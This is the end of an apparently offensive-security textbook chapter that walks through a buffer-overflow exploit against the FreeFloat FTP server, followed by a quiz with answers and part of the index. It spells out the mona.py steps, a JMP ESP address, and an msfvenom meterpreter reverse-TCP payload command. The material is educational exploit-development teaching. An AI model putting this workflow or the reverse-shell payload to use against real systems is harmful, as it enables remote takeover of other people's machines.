As we can see in *[Figure 10.23](#c10.xhtml_fig10_23)*, we have flooded the stack with different characters to know which area we need to overwrite, so we have used As, Bs and Cs characters, so those characters will tell us where we have landed in the stack. The idea behind using different characters is to know the size of the test of our characters needed. And as seen in *[Figure 10.23](#c10.xhtml_fig10_23)*, we have located the EIP register, so we are going to generate unique characters that combine the size of As, Bs, and Cs, so it will inject into the vulnerable software and overwrite the EIP.

The next step is to determine how much data we need to push onto the stack to reach the EIP register and overwrite it. In many cases, as we mentioned before in the DLLs section we can locate an instruction to reference in the EIP such as jump to ESP as the available space are located there, which will help us to know how much data we need to push in that space as our shellcode will be located in that small part of the space. We will understand more in the practical part, but before that let’s understand the immunity debugger first.

# [Immunity Debugger](#toc.xhtml_s294a)

Immunity debugger is a great and powerful debugger tool and allows us to use Python scripts to automate many processes. Immunity debugger is used to write exploits, malware analysis, and reverse engineering. It has a friendly graphical interface along with a command line:

![](images/Figure-10.24.jpg)

**Figure 10.24:** Immunity Debugger

In the immunity debugger interface, we have four windows as we see in *[Figure 10.24](#c10.xhtml_fig10_24)*, which are the following:

*   **CPU Instructions or Disassembly**: It displays the memory address, assembly instructions, instruction operation code (**`opcode`**), current execution point, comments, and the names of the functions.
*   **Register**: It displays the general-purpose registers, instruction pointer (EIP), and flags which are with the state of the running program.
*   **Stack**: It displays the current state of the stack and displays the ESP (stack pointer register) and shows the data located at the address in the stack.
*   **Dump**: This displays the content of the application's memory and shows in the hex view format.

# [Fuzzing](#toc.xhtml_s295a)

Fuzzing is an automated process to find software bugs/vulnerability, it works by sending random injected data to the different functionalities of software until one bug pop up, usually the bug appears if the software crashes, then the attacker will analyze where this crash happened or the injected data hit the functionality that makes the software crash. For example, when software expects to form the user to submit a password that consists of 8 characters, but the user submits 20 or 255 characters, with no size checking, it will cause the software crash and so it may lead to exploitable buffer overflows or DDoS. Fuzzing works towards application, software, protocols. etc. We will learn how to create a fuzzing script using Python, later in this chapter.

# [Basic Buffer Overflow](#toc.xhtml_s296a)

Buffer overflow is a section of memory allocated that contains anything from character strings to an array of integers that are used by programs. The buffer overflow occurs when the software/application puts more data in a buffer than it can handle, which causes the data to overflow into the storage. Buffer Overflow vulnerability can cause risks like program or system crashes and remote/local code execution. Let’s take an example:

![](images/Figure-10.25.jpg)

**Figure 10.25:** Simple C Vulnerable Program – Buffer Overflow

As we can see in *[Figure 10.25](#c10.xhtml_fig10_25)*, we have a simple C code that accepts a password of 20 characters and then we print the password. We can compile the .C in Linux using GCC by the following command:

**`gcc buffer.c –o buffer)`**

![](images/Figure-10.26.jpg)

**Figure 10.26:** Simple C Vulnerable Program – Buffer Overflow – Part 2

As we can see in *[Figure 10.26](#c10.xhtml_fig10_26)*, we have compiled the C program and enter less than 20 characters and the program prints our input and the program exits normally. When we enter more than 20 characters it shows us stack smashing detected which is a term that refers to a bug in the code that can cause a buffer overflow and a flag used by **`gcc`** to check buffer overflow, but we can deactivate that flag by using

**`-fno-stack-protector`**

![](images/Figure-10.27.jpg)

**Figure 10.27:** Simple C Vulnerable Program – Buffer Overflow – Part 3

In *[Figure 10.27](#c10.xhtml_fig10_27)* we have complied the C program using **`-fno-stack-protector`** flag and when we entered more than 20 characters it gives us a segmentation fault.

Let take another example with a simple C code and analyze the buffer overflow with GDB assembly before we exploit the vulnerable software:

![](images/Figure-10.28.jpg)

**Figure 10.28:** C Vulnerable Program – Buffer Overflow – Part 1

We have a simple C code in *[Figure 10.28](#c10.xhtml_fig10_28)*, and as we can see the first entry point of the program is **`main()`** which is the calling **`func`** function that has the parameter .**`argv[1]`**. Then we have the return address which is return 0; will be pushed on the stack after the function exits.

We have also the buffer size which is 50 with the **`strcpy`** function which will copy the parameter into the buffer. And we know that EBP is used to refer to the local variables and parameters, so the stack will have the buffer size 50, the return address, and the EBP. Let’s compile the program and exam it through the GDB assembly:

![](images/Figure-10.29.jpg)

**Figure 10.29:** C Vulnerable Program – Buffer Overflow – Part 2

As we can see in *[Figure 10.29](#c10.xhtml_fig10_29)*, we have compiled the program using CC and run it inside GDB. We put more characters in more than 50 buffer sizes which gives us a segmentation fault because our return address was overwritten:

![](images/Figure-10.30.jpg)

**Figure 10.30:** C Vulnerable Program – Buffer Overflow – Part 3

As we can see in *[Figure 10.30](#c10.xhtml_fig10_30)*, we have looked at the registers by using the info registers command and as we can see that the EIP, EBX, and EBP registers were overwritten with the 0x41414141 address. To be able to exploit that program, we need to change the return address to somewhere else like our shellcode. But let’s do that through a known vulnerable program.

# [Writing a Buffer Overflow Exploit](#toc.xhtml_s297a)

Before we start to exploit the free float FTP server which is a vulnerable and old FTP server, we need to understand the first step in exploitation development that is to understand the program/application very well and its functionalities. So, we can find any weaknesses or bugs.

In our example with **`FreeFloat`** the FTP server is installed in our Windows XP virtual machine. We know how the commands look like that is being sent from the client to the server through WireShark:

![](images/Figure-10.31.jpg)

**Figure 10.31:** Wireshark – FreeFloat FTP server commands

As we can see in *[Figure 10.31](#c10.xhtml_fig10_31)*, we know that the commands between the client and the server USER – PASS – SYST – LIST, and based on the server response we can write the right fuzzing script for the target program those commands, however, those are not the full commands between the client and the server. In our example here, we are going to target the **`REST`** command which is responsible for file transfer that is to be restarted:

![](images/Figure-10.32.jpg)

**Figure 10.32:** Fuzzing script for Free Float FTP

As we can see in *[Figure 10.32](#c10.xhtml_fig10_32)*, we imported the socket module and sys, we take the target IP and the target port then we submit the user and pass value and once we authenticated to the server, it will send the **`REST`** command with A * 1000 which the program will receive and so it will crash:

![](images/Figure-10.33.jpg)

**Figure 10.33:** Free Float FTP - Crash

As we can see in *[Figure 10.33](#c10.xhtml_fig10_33)*, the free float FTP server has crashed because it received data more than it can handle, which may indicate buffer overflow vulnerability. So, let’s repeat the crash but inside our immunity debugger:

![](images/Figure-10.34.jpg)

**Figure 10.34:** Free Float FTP – Crash inside immunity

As we can see in *[Figure 10.34](#c10.xhtml_fig10_34)*, we have re-run our script and repeated the crash inside the immunity debugger. We see that the EIP register was overwritten 41414141 which is the HEX value of letter A which we sent by our script and the program crash because EIP is an invalid memory address.

The next is to install **`mona.py`** which is **`pycommand`** for immunity debugger that can be used for address search, egg hunter generation, pattern generation, comparison, and so on. We can install **`mona.py`** in (**`C:\Program Files\Immunity Inc\Immunity Debugger\PyCommands`**) or we can change the directory and configure immunity to locate **`mona.py`** in the new folder by running this command in immunity down bar **`(!mona config -set workingfolder c:\newfolder\%p`**):

To be able to exploit the free float FTP server, we need the following steps:

1.  We need to find the offset on the buffer to our four bytes that will overwrite the EIP.
2.  We need to find a free space for our shellcode.
3.  We need to use (Jump ESP) to jump to our shellcode in memory.
4.  Finally, we need to build our payload.

# [The offset of the EIP](#toc.xhtml_s298a)

The first step is to find the offset in the buffer to overwrite the EIP. This will allow us to control the execution flow. We can achieve that by using the pattern create in mona.py. This feature will allow us to create a cyclic pattern in which every 3 characters is unique. That will allow us to know the four bytes of the pattern in the EIP when the application crashes. We can use this command in the immunity down bar (**`!mona pc 1000`**):

![](images/Figure-10.35.jpg)

**Figure 10.35:** Pattern Create in Mona.py

As we can see in *[Figure 10.35](#c10.xhtml_fig10_35)*, the pattern was created. For example, Aa0Aa1Aa2Aa3Aa4A… and it will be saved in a log file. We can replace the A x 1000 in our script with this pattern:

![](images/Figure-10.36.jpg)

**Figure 10.36:** Fuzzing script with our pattern

The next step is to re-open the free float in immunity and execute our script:

![](images/Figure-10.37.jpg)

**Figure 10.37:** Our generated pattern in immunity

As we can see in *[Figure 10.37](#c10.xhtml_fig10_37)*, the program crash and immunity debugger the EIP has overwritten with the unique 4 bytes pattern. The crash value is 32694131, this value will be somewhere in the pattern we generated before. The next step is to know the offset by search in the pattern how many bytes that lead to our value. We can achieve this by using the **`findmsp`** command which will show us the EIP offset. Execute this command in immunity down bar (**`!mona findmsp`**):

![](images/Figure-10.38.jpg)

**Figure 10.38:** !mona findmasp in immunity

As we can see in *[Figure 10.38](#c10.xhtml_fig10_38)*, our EIP offset is 245 bytes. The following 4 bytes after this offset will overwrite the EIP. Also, **`findmasp`** will be saved in a log file in the immunity installed folder.

# [Free-Space for our Shellcode](#toc.xhtml_s299a)

Since we control the execution flow, the next step is to find a space to put our shellcode which will give us the actual interactive shell to the system. If we view our **`findmsp`** log file will find that there are 742 bytes free space in ESP and we notice that ESP is close to EIP. We need to subtract EIP Offset 245 from ESP value 258\. We have only 11 bytes, and since we will write 4 bytes into the EIP, we will subtract 4 from 11 then we will have 7 bytes. So ESP offset is 7 bytes behind EIP

We need to apply these calculations because that will help us build our exploit and overwrite the EIP with the memory address of JMP ESP and write our shellcode in the ESP. To achieve that we need to get the memory address of our CPU instruction that makes jump to ESP we can do that by running the following command in the immunity down bar (**`!mona jmp -r ESP`**):

![](images/Figure-10.39.jpg)

**Figure 10.39:** !mona findmasp in immunity

As we can see in *[Figure 10.39](#c10.xhtml_fig10_39)*, we have found many JMP ESP instructions that are inside the DLLs loaded in memory at execution time and process binary. All we need is to choose the JMP ESP instructions that do not support the ASLR protection. We will know about ASLR later in the chapter. So, simply we need to overwrite EIP with the address on one of these instructions, which will make a jump to our payload.

# [Removing Bad Characters](#toc.xhtml_s300a)

The next step is to remove bad characters, most probably our shellcode will have bad characters and our JMP ESP instructions may contain those bad characters. Removing bad characters can break our shellcode so we need to find and remove them. The following are the most common bad characters:

| **00** | **(NULL)** |
| 0A | (Line Feed \n) |
| FF | (Form Feed \f) |
| 0D | (Carriage Return \r) |

**Table 10.1**

The process will start by creating possible characters in HEX 0x00 till 0xff and put them in our script, and then we launch the script, after the program crash, we will see if the array has changed, so it's a bad character then we remove that bad character. We can use **`mona.py`** to create that array by using the following command (**`!mona bytearray`**):

![](images/Figure-10.40.jpg)

**Figure 10.40:** !mona byte array in immunity

As we can see in *[Figure 10.40](#c10.xhtml_fig10_40)*, the byte array has been created and we can use it in our script and launch the script against the free float. When the program crash runs the following command in immunity 0x00BFFC2C which will make mona.py compare that address (ESP address) with the byte array file. Note: This address is for windows XP:

![](images/Figure-10.41.jpg)

**Figure 10.41:** !mona byte array in immunity

As we can see in *[Figure 10.41](#c10.xhtml_fig10_41)*, it shows us 00 NULL bytes as a bad character which corrupts the first byte so we can re-generate the array by removing the bad character by typing the following command (**`!mona bytearray -cpb \x00`**):

![](images/Figure-10.42.jpg)

**Figure 10.42:** !mona remove bad character in immunity

As we can see in *[Figure 10.42](#c10.xhtml_fig10_42)*, the byte array has been re-generated without the bad character (x00). So you can repeat that process again (**`!mona compare -f bytearray.bin -a 0x00BFFC2C`**) and then again remove the next bad character (**`!mona bytearray -cpb \x00\x0a`**) and so on.

# [Building Our Exploit](#toc.xhtml_s301a)

Since we have removed all bad characters, now let’s build our payload. We are going to replace the byte array in our script with a test shellcode as the following figure:

![](images/Figure-10.43.jpg)

**Figure 10.43:** Exploit script with a test shellcode

As we can see in *[Figure 10.43](#c10.xhtml_fig10_43)*, in line 10, we have put **`\xcc`** as a test shellcode which is an opcode for a breakpoint for the EIP to make sure our exploit is working fine. In line 16, we have put byte array 7 bytes behind our EIP by adding 7 Cs so the ESP will point directly to our byte array after the program crash. In line 18, we added Ds for the remaining buffer length.

In line 13, we have chosen the JMP ESP instruction to overwrite EIP and we have chosen the USER32 DLL address 7e429353 and we have written it in little endian (**`\x53\x93\x42\x7e`**) since we are dealing with x86 architecture. Let’s re-open the free float on immunity debugger and execute our script:

![](images/Figure-10.44.jpg)

**Figure 10.44:** Exploit script in Immunity Debugger

As we can see in *[Figure 10.44](#c10.xhtml_fig10_44)*, we have executed our script but this time the program didn’t crash instead it hit one of our breakpoints and paused the debugger, which indicates our control of the execution flow.

The last step is to create a payload using **`msfvenom`** with escaping the bad characters using the following command and steps:

1.  Create the payload: (**`sudo msfvenom -p windows/meterpreter/reverse_tcp LHOST=<IP> LPORT<4444> -e x86/shikata_ga_nai -b "\x00\x0a\x0d" -f –c`**).
2.  Replace the test shellcode in our script with the msfvenom shellcode.
3.  Start Metasploit handler (use **`exploit/multi/handler`**).
4.  Reopen the free float FTP and execute the exploit script – YOU GOT A SHELL.

# [Exploit Development Protections](#toc.xhtml_s302a)

Exploitation development is not that easy as we see in the free float FTP server, nowadays we have a lot of protection mechanisms that makes discovering the buffer overflow a hard task.

One of these protections is **Execution Prevention** (**DEP**): It is a system-level memory protection DEP provides the system to mark one or more pages in the memory as non-executable. There is a technique that can bypass DEP such as make overwriting the **Structured Exception Handling** (**SEH**) run our shellcode.

Another protection mechanism being implemented in almost all the operating systems is the **Address Space Layer Randomization** (**ASLR**): ASLR is a guard against buffer overflow and it works by randomizing the location in memory, in other words, it makes the memory addresses of the running processes on systems not predictable. Also, some techniques can bypass ASLR by building the exploit in memory with the components of shared libraries that have consistent memory locations. This technique is called **Return-Oriented Programming** (**ROP**).

# [Conclusion](#toc.xhtml_s303a)

In this chapter, we started to learn about Intel CPU Architecture (x86) registers such as general-purpose, special purpose, segment, and EFLAGS Registers. Then we moved to Windows Memory Structure and learned about Kernel, Process Environment Block (PEB), and Thread Environment Block (TEB).

We also have learned about Portable Executable and DLLs and how DLLs are being used in exploitation development. We have learned about big and little endian, the difference between them, how they are useful in writing exploits, and how to write a Python script to convert them.

We have got deep information about stack and heap, how the stack flow is working and how we can manipulate the stack. We also learned what is fuzzing and how to write fuzzing scripts using Python.

We get practical on how to use immunity debugger, how to write basic buffer flow exploit using python and how to find a free space for our shellcode moving to remove the bad characters. Finally, we have simple learning on the different exploit development protections.

# [Multiple Choice Questions](#toc.xhtml_s304a)

# [General Questions](#toc.xhtml_s305a)

1.  True or false: EAX: Is a base register that has no specific or special purpose
2.  True or false: EDX: It is a data register and is used for complex calculations.
3.  True or false: EDI: It is a base pointer that points to the bottom of the stack.
4.  True or false: EIP: It points to the memory address of the next instruction to be executed by the CPU.
5.  True or false: Segment Registers: They are a group of 32-bit registers that are defined in a program for containing data, code and stack.
6.  True or false: Direction Flag (DF): It indicates that the signed arithmetic operation result is too small or too large to fit into the destination.
7.  True or false: In Win32 the address range is from 0x00000000 to 0xFFFFFFFF.
8.  True or false: Stack is LIFO (last in, first out).
9.  True or false: HEAP is the segment where usually the dynamic memory allocated is used to store arrays and global variables.
10.  True or false: rdata section: It holds the executable code or executable instructions.
11.  True or false: Big and little endian refers to the formats of byte arrangement.
12.  True or false: Technique Return-Oriented Programming (ROP) is used to bypass ASLR.

# [Answers](#toc.xhtml_s306a)

# [General Questions](#toc.xhtml_s307a)

1.  False
2.  True
3.  False
4.  True
5.  False
6.  False
7.  True
8.  True
9.  True
10.  False
11.  True
12.  True

# [Programming Challenge](#toc.xhtml_s308a)

The new software was released (Easy RM to MP3 Converter) and as an exploit developer, you are required to find a buffer overflow on this software and build your exploit code.

# [Further Readings](#toc.xhtml_s309a)

*   **Exploit development articles**: **[https://www.corelan.be/index.php/articles/](https://www.corelan.be/index.php/articles/)**
*   **Assembly Tutorials**: **[https://www.tutorialspoint.com/assembly_programming/index.htm](https://www.tutorialspoint.com/assembly_programming/index.htm)**
*   **Physical and Virtual Memory in Windows 10**: **[https://answers.microsoft.com/en-us/windows/forum/windows_10-performance/physical-and-virtual-memory-in-windows-10/e36fb5bc-9ac8-49af-951c-e7d39b979938?auth=1](https://answers.microsoft.com/en-us/windows/forum/windows_10-performance/physical-and-virtual-memory-in-windows-10/e36fb5bc-9ac8-49af-951c-e7d39b979938?auth=1)**

# [Index](#toc.xhtml_ind)

Symbols

802.11 networking standards

802.11a [197](#c07.xhtml_page197)

802.11b [197](#c07.xhtml_page197)

802.11g [197](#c07.xhtml_page197)

802.11n [197](#c07.xhtml_page197)

802.11 packet headers [196](#c07.xhtml_page196)

A

Access Point (AP) [113](#c04.xhtml_page113)

ACK scanning method [136](#c05.xhtml_page136)

Acronym of Advanced Encryption Standard (AES) [15](#c01.xhtml_page15)

active physical assessment [7](#c01.xhtml_page7)

SMS phishing [7](#c01.xhtml_page7)

Address Resolution Protocol (ARP) [159](#c05.xhtml_page159)

Address Space Layout Randomization (ASLR) [15](#c01.xhtml_page15)

Advanced Encryption Standards (AES) [14](#c01.xhtml_page14)

aircrack [200](#c07.xhtml_page200)

aireplay [200](#c07.xhtml_page200)

airodump [200](#c07.xhtml_page200)

American Standard Code for Information Interchange (ASCII) [52](#c02.xhtml_page52)

Android Application Package (APK) [16](#c01.xhtml_page16)

Android Debug Bridge (ADB) [18](#c01.xhtml_page18)

ANonce [114](#c04.xhtml_page114)

API socket functions and modules [116](#c04.xhtml_page116)

arithmetic operators [44](#c01.xhtml_page44)

ARP packet header [159](#c05.xhtml_page159)-[162](#c05.xhtml_page162)

hardware address length [160](#c05.xhtml_page160)

hardware type [159](#c05.xhtml_page159)

opcode [160](#c05.xhtml_page160)

protocol address length [160](#c05.xhtml_page160)

protocol type [160](#c05.xhtml_page160)

sender hardware address [160](#c05.xhtml_page160)

sender protocol address [160](#c05.xhtml_page160)

target hardware address [160](#c05.xhtml_page160)

target protocol address [160](#c05.xhtml_page160)

ARP ping method [151](#c05.xhtml_page151), [152](#c05.xhtml_page152)

ASCII table

URL [52](#c02.xhtml_page52)

assignment operators [43](#c01.xhtml_page43)

asymmetric encryption [54](#c02.xhtml_page54)

auxiliary modules, MSF modules [21](#c01.xhtml_page21)

B

basic packet sniffer

creating [175](#c06.xhtml_page175), [176](#c06.xhtml_page176)

Basic Service Set Identifiers (BBSID) [197](#c07.xhtml_page197)

Beacon frame [199](#c07.xhtml_page199)

BeautifulSoup Parsing URL’s [228](#c08.xhtml_page228)-[230](#c08.xhtml_page230)

Big and Little endian [293](#c10.xhtml_page293), [294](#c10.xhtml_page294)

black box

working [9](#c01.xhtml_page9)

blue team assessments [8](#c01.xhtml_page8)

buffer overflow [297](#c10.xhtml_page297)

bad characters, removing [305](#c10.xhtml_page305)-[307](#c10.xhtml_page307)

exploit, building [307](#c10.xhtml_page307), [308](#c10.xhtml_page308)

exploit, writing [300](#c10.xhtml_page300)-[302](#c10.xhtml_page302)

free-space for shellcode [304](#c10.xhtml_page304), [305](#c10.xhtml_page305)

offset of EIP [302](#c10.xhtml_page302)-[304](#c10.xhtml_page304)

simple C vulnerable program [297](#c10.xhtml_page297)-[299](#c10.xhtml_page299)

Burp Suite [24](#c01.xhtml_page24)

features [24](#c01.xhtml_page24)

intruder [24](#c01.xhtml_page24)

repeater [24](#c01.xhtml_page24)

scanner [24](#c01.xhtml_page24)

spider [24](#c01.xhtml_page24)

business logic vulnerabilities [269](#c09.xhtml_page269)-[271](#c09.xhtml_page271)

C

client-side testing [17](#c01.xhtml_page17)

combined box testing [10](#c01.xhtml_page10)

Command and Control (C2) communication [186](#c06.xhtml_page186)

comments, Python 3 [45](#c01.xhtml_page45)

common business logic attack vectors [270](#c09.xhtml_page270)

common mobile application VAPT tools [17](#c01.xhtml_page17), [18](#c01.xhtml_page18)

Common Vulnerability Scoring System Version 3.0 Calculator (CVSS)

URL [5](#c01.xhtml_page5)

comparison operators [43](#c01.xhtml_page43)

conditional handlers [42](#c01.xhtml_page42)

conversions, Python 3 [36](#c01.xhtml_page36), [37](#c01.xhtml_page37)

Counter Mode CBC-MAC Protocol (CCMP) [14](#c01.xhtml_page14)

cracking tools [25](#c01.xhtml_page25)

credential attacks

offline credential attacks [57](#c02.xhtml_page57)

online credential attacks [56](#c02.xhtml_page56), [57](#c02.xhtml_page57)

types [56](#c02.xhtml_page56)

Cross-Site Scripting (XSS) [250](#c09.xhtml_page250)

client-side attack [253](#c09.xhtml_page253)

custom.py [260](#c09.xhtml_page260)

Dom XSS [255](#c09.xhtml_page255)

reflected XSS [254](#c09.xhtml_page254)

server-side attack [253](#c09.xhtml_page253)

stored or persistent XSS [254](#c09.xhtml_page254), [255](#c09.xhtml_page255)

verification script 1 [256](#c09.xhtml_page256)

verification script 2 [257](#c09.xhtml_page257)

verification script 3 [258](#c09.xhtml_page258)

verification script 4 [258](#c09.xhtml_page258)

verification script 5 [259](#c09.xhtml_page259)

verification script 6 [260](#c09.xhtml_page260)

verification script 7 [261](#c09.xhtml_page261)

verification script, executing [261](#c09.xhtml_page261)-[264](#c09.xhtml_page264)

Cross-Site Trace (XST) attack [250](#c09.xhtml_page250), [251](#c09.xhtml_page251)

crypto world

types [52](#c02.xhtml_page52)

custom packet

ARP packet header [159](#c05.xhtml_page159)

creating [157](#c05.xhtml_page157)

data, hiding in ICMP packet [162](#c05.xhtml_page162), [163](#c05.xhtml_page163)

ICMP packet header [158](#c05.xhtml_page158)

Scapy ARP poisoning [163](#c05.xhtml_page163)-[165](#c05.xhtml_page165)

D

Damn Vulnerable Web App (DVWA)

URL [224](#c08.xhtml_page224)

Datagram Protocol (UDP) [116](#c04.xhtml_page116)

death authentication, with Python [216](#c07.xhtml_page216), [217](#c07.xhtml_page217)

DeAuthentication packet [203](#c07.xhtml_page203)

deeper inside systems communication [104](#c04.xhtml_page104), [105](#c04.xhtml_page105)

dictionaries, Python 3 [38](#c01.xhtml_page38), [39](#c01.xhtml_page39)

different assessment methodologies

black box [9](#c01.xhtml_page9)

combined box testing [10](#c01.xhtml_page10)

gray box [10](#c01.xhtml_page10)

reverse engineering engagements [10](#c01.xhtml_page10)

white box [10](#c01.xhtml_page10)

Differentiated Services Code Point (DSCP) [108](#c04.xhtml_page108)

Digital Signature Algorithm (DSA) [54](#c02.xhtml_page54)

DNS queries

iterative query [126](#c04.xhtml_page126)

non-recursive query [126](#c04.xhtml_page126)

recursive query [126](#c04.xhtml_page126)

DNS records

Address Mapping Record (A Record) [126](#c04.xhtml_page126)

An SRV (Service) record [127](#c04.xhtml_page127)

A TXT (Text) Record [127](#c04.xhtml_page127)

Canonical Name Record (CNAME Record) [126](#c04.xhtml_page126)

IP Version 6 Address Record (AAAA Record) [126](#c04.xhtml_page126)

Mail Exchange Record (MX Record) [126](#c04.xhtml_page126)

Name Server Records (NS Record) [126](#c04.xhtml_page126)

Reverse-lookup Pointer Records (PTR Record [127](#c04.xhtml_page127)

Start of Authority Record (SOA) [127](#c04.xhtml_page127)

Zone Transfer [127](#c04.xhtml_page127)

documents

extracting [233](#c08.xhtml_page233)

Dom XSS [255](#c09.xhtml_page255)

Dynamic Link Libraries (DDLs) [292](#c10.xhtml_page292)

E

EAPoL [114](#c04.xhtml_page114)

EFLAGS register [280](#c10.xhtml_page280)

Auxiliary Carry Flag (AF) [281](#c10.xhtml_page281)

Carry Flag (CF) [281](#c10.xhtml_page281)

Direction Flag (DF) [281](#c10.xhtml_page281)

Interrupt Flag (IF) [281](#c10.xhtml_page281)

Overflow Flag (OF) [281](#c10.xhtml_page281)

Parity Flag (PF) [281](#c10.xhtml_page281)

Sign Flag (SF) [281](#c10.xhtml_page281)

Trap Flag (TF) [281](#c10.xhtml_page281)

Zero Flag (ZF) [281](#c10.xhtml_page281)

EIP [295](#c10.xhtml_page295)

elif statement [40](#c01.xhtml_page40)

encoder modules, MSF modules [22](#c01.xhtml_page22)

encoding [52](#c02.xhtml_page52)

encryption [53](#c02.xhtml_page53)

symmetric encryption [53](#c02.xhtml_page53)

ethernet frames architecture [107](#c04.xhtml_page107)

ethernet network [106](#c04.xhtml_page106)

evil twin attack [208](#c07.xhtml_page208)

exceptions handling [42](#c01.xhtml_page42)

Execution Prevention (DEP) [309](#c10.xhtml_page309)

Explicit Congestion Notification (ECN) [108](#c04.xhtml_page108)

exploitation tools [20](#c01.xhtml_page20)

exploit development protections [309](#c10.xhtml_page309)

exploit modules, MSF modules [21](#c01.xhtml_page21)

T Client-Side [22](#c01.xhtml_page22)

T Server-Side [22](#c01.xhtml_page22)

exploits writing [4](#c01.xhtml_page4)

Extended Service Set Identifier (EESID) [198](#c07.xhtml_page198)

Extended SMTP (ESMTP) [76](#c03.xhtml_page76)

Extensible Authentication Protocol (EAP) [14](#c01.xhtml_page14)

eXtensible Markup Language (XML) [98](#c03.xhtml_page98)

F

file transfer protocol (FTP) [81](#c03.xhtml_page81)

fluxion attack

mechanism [209](#c07.xhtml_page209)-[211](#c07.xhtml_page211)

fluxion tool [209](#c07.xhtml_page209)

for loops [41](#c01.xhtml_page41)

FTP brute force attack [81](#c03.xhtml_page81)-[85](#c03.xhtml_page85)

functions, Python 3 [45](#c01.xhtml_page45)

fuzzing [296](#c10.xhtml_page296), [297](#c10.xhtml_page297)

G

general purpose registers [277](#c10.xhtml_page277)

EAX [277](#c10.xhtml_page277)

EBX [278](#c10.xhtml_page278)

ECX [278](#c10.xhtml_page278)

EDX [278](#c10.xhtml_page278)

gray box [10](#c01.xhtml_page10)

Group Temporal Key (GTK) [114](#c04.xhtml_page114)

H

hacking

origin [4](#c01.xhtml_page4)

Hardware Access Layer (HAL) [282](#c10.xhtml_page282)

hashing [55](#c02.xhtml_page55)

heap [290](#c10.xhtml_page290), [291](#c10.xhtml_page291)

hidden web directories [237](#c08.xhtml_page237)-[239](#c08.xhtml_page239)

HTTP methods, with Python [222](#c08.xhtml_page222), [223](#c08.xhtml_page223)

Hybrid Attack [57](#c02.xhtml_page57)

Hydra

example [25](#c01.xhtml_page25)

Hypertext Markup Language (HTML) [98](#c03.xhtml_page98)

I

ICMP packet

data, hiding in [162](#c05.xhtml_page162), [163](#c05.xhtml_page163)

ICMP packet header [158](#c05.xhtml_page158)

examples of message types and codes [158](#c05.xhtml_page158)

if/else statements [39](#c01.xhtml_page39), [40](#c01.xhtml_page40)

images

extracting [233](#c08.xhtml_page233)

images metadata [234](#c08.xhtml_page234)-[236](#c08.xhtml_page236)

immunity debugger [296](#c10.xhtml_page296)

CPU instructions or disassembly [296](#c10.xhtml_page296)

dump [296](#c10.xhtml_page296)

register [296](#c10.xhtml_page296)

stack [296](#c10.xhtml_page296)

Imperva Incapsula [267](#c09.xhtml_page267)

import colorama [31](#c01.xhtml_page31)

Incognito [26](#c01.xhtml_page26)

Individualized Data Protection (IDP) [212](#c07.xhtml_page212)

information gathering

with Shodan [246](#c09.xhtml_page246)-[250](#c09.xhtml_page250)

initialization vectors (IVs) [14](#c01.xhtml_page14)

inline (non-staged) payloads, MSF modules [22](#c01.xhtml_page22)

Intel CPU architecture (x86) [276](#c10.xhtml_page276), [277](#c10.xhtml_page277)

Internet Control Message Protocol (ICMP) [122](#c04.xhtml_page122)

iOS architecture [15](#c01.xhtml_page15)

IP address [105](#c04.xhtml_page105)

iPhone Application Archive (IPA) [17](#c01.xhtml_page17)

IP packet architecture [108](#c04.xhtml_page108)

destination address [109](#c04.xhtml_page109)

flags [108](#c04.xhtml_page108)

fragment offset [108](#c04.xhtml_page108)

header checksum [109](#c04.xhtml_page109)

identification [108](#c04.xhtml_page108)

IHL [108](#c04.xhtml_page108)

options [109](#c04.xhtml_page109)

protocol [109](#c04.xhtml_page109)

source address [109](#c04.xhtml_page109)

time to live [109](#c04.xhtml_page109)

total length [108](#c04.xhtml_page108)

types of services [108](#c04.xhtml_page108)

version [108](#c04.xhtml_page108)

J

John the Ripper [25](#c01.xhtml_page25)

example [26](#c01.xhtml_page26)

K

kernel [282](#c10.xhtml_page282)

KRACK attacks [206](#c07.xhtml_page206)

L

length, in Python 3 [36](#c01.xhtml_page36)

lists, in Python 3 [37](#c01.xhtml_page37)

Local Area Network (LAN) [106](#c04.xhtml_page106)

Local File Inclusion (LFI) vulnerability [53](#c02.xhtml_page53)

logical and membership operators [44](#c01.xhtml_page44)

Logical Link Control (LLC) layer [106](#c04.xhtml_page106)

M

Maltego [20](#c01.xhtml_page20)

Mask Attack [58](#c02.xhtml_page58)

Maximum Transmission Unit (MTU) [136](#c05.xhtml_page136)

Media Access Control (MAC) protocol [106](#c04.xhtml_page106)

Metasploit

architecture [21](#c01.xhtml_page21)

components [21](#c01.xhtml_page21)

MIC [114](#c04.xhtml_page114)

Mimikatz [26](#c01.xhtml_page26)

mobile application penetration testing [14](#c01.xhtml_page14)

Andriod architecture [16](#c01.xhtml_page16)

client-side testing [17](#c01.xhtml_page17)

iOS architecture [15](#c01.xhtml_page15)

mobile application vulnerabilities [18](#c01.xhtml_page18)

most common hacking libraries

Impacket [32](#c01.xhtml_page32)

Python Nmap (libnmap) [32](#c01.xhtml_page32)

Requests/BeautifulSoup [32](#c01.xhtml_page32)

scapy [32](#c01.xhtml_page32)

Socket [32](#c01.xhtml_page32)

urllib3 [32](#c01.xhtml_page32)

MSF modules

auxiliary modules [21](#c01.xhtml_page21)

encoder modules [22](#c01.xhtml_page22)

exploit modules [21](#c01.xhtml_page21)

inline (non-staged) payloads [22](#c01.xhtml_page22)

NOP modules [22](#c01.xhtml_page22)

post modules [22](#c01.xhtml_page22)

stager payloads [22](#c01.xhtml_page22)

Multipurpose Internet Mail Extensions (MIME) [79](#c03.xhtml_page79)

N

National Security Algorithm (CNSA) Suite [212](#c07.xhtml_page212)

Netcat (NC) [20](#c01.xhtml_page20)

network analysis

with Scapy [181](#c06.xhtml_page181)

network discovery

with Scapy [144](#c05.xhtml_page144)-[149](#c05.xhtml_page149)

Network Management System (NMS) [172](#c06.xhtml_page172)

Network Mapper (NMAP)

execution example [19](#c01.xhtml_page19)

URL [19](#c01.xhtml_page19)

network monitoring [170](#c06.xhtml_page170)

data and protocols monitor [171](#c06.xhtml_page171)

importance [171](#c06.xhtml_page171)

security monitoring [172](#c06.xhtml_page172)

socket library used [174](#c06.xhtml_page174)-[180](#c06.xhtml_page180)

storage monitoring [172](#c06.xhtml_page172)

traffic monitoring [172](#c06.xhtml_page172)

with SCAPY [181](#c06.xhtml_page181)

network monitoring tools

SNMP [172](#c06.xhtml_page172)

SNMP agent [172](#c06.xhtml_page172)

SNMP manager [172](#c06.xhtml_page172)

SNMP strings [172](#c06.xhtml_page172)

syslog [174](#c06.xhtml_page174)

Windows Machine Interface (WMI) [174](#c06.xhtml_page174)

Nmap [134](#c05.xhtml_page134)

NMAP Scripting Engine (NSE) [19](#c01.xhtml_page19)

